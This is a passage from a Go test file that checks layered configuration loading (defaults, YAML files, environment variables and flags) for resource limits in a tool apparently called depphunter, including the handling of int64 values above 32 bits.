		config.MaxSymbols != 1_000_000 || config.MaxTime != 5*time.Minute || config.MaxMemory != 0 {
		t.Errorf("defaults: %+v", config)
	}

	write(t, filepath.Join(user, "config.yaml"), "max_files: 500000\nmax_time: 20m\n")
	write(t, filepath.Join(root, ProjectFile), "max_files: 0\nmax_symbols: 0\nmax_memory: -1\n")
	config, err = load(t, []string{"--max-dirs", "7", "--max-memory", "2147483648", root},
		map[string]string{"DEPPHUNTER_MAX_BYTES": "1024"}, user)
	if err != nil {
		t.Fatal(err)
	}
	if config.MaxFiles != 500_000 || config.MaxTime != 20*time.Minute || config.MaxDirectories != 7 ||
		config.MaxBytes != 1024 || config.MaxSymbols != 1_000_000 || config.MaxMemory != 2<<30 {
		t.Errorf("layered: %+v", config)
	}

	for _, arguments := range [][]string{{"--max-files", "-1"}, {"--max-time", "-1s"}, {"--max-memory", "-2"}} {
		if _, err := load(t, append(arguments, root), nil, ""); err == nil {
			t.Errorf("%v accepted", arguments)
		}
	}
}

// The int64 flags keep values beyond 32 bits on every architecture, beat the
// environment and the files as other flags do, and leave them be when not given.
// CI runs this under GOARCH=386 too, where viper's own flag binding wraps them.
//
// Verifies: REQ-CFG-005, REQ-DIST-015
func TestInt64FlagsBeyond32Bits(t *testing.T) {
	root, user := t.TempDir(), t.TempDir()
	write(t, filepath.Join(user, "config.yaml"), "max_file_size: 4294967296\nmax_bytes: 4294967296\nmax_memory: 4294967296\n")
	environment := map[string]string{"DEPPHUNTER_MAX_BYTES": "8589934592", "DEPPHUNTER_MAX_MEMORY": "8589934592"}

	config, err := load(t, []string{root}, environment, user)
	if err != nil {
		t.Fatal(err)
	}
	if config.MaxFileSize != 4<<30 || config.MaxBytes != 8<<30 || config.MaxMemory != 8<<30 {
		t.Errorf("no flags: %+v", config)
	}

	config, err = load(t, []string{"--max-file-size", "2147483648", "--max-bytes", "3221225472",
		"--max-memory", "17179869184", root}, environment, user)
	if err != nil {
		t.Fatal(err)
	}
	if config.MaxFileSize != 2<<30 || config.MaxBytes != 3<<30 || config.MaxMemory != 16<<30 {
		t.Errorf("flags: %+v", config)
	}
}
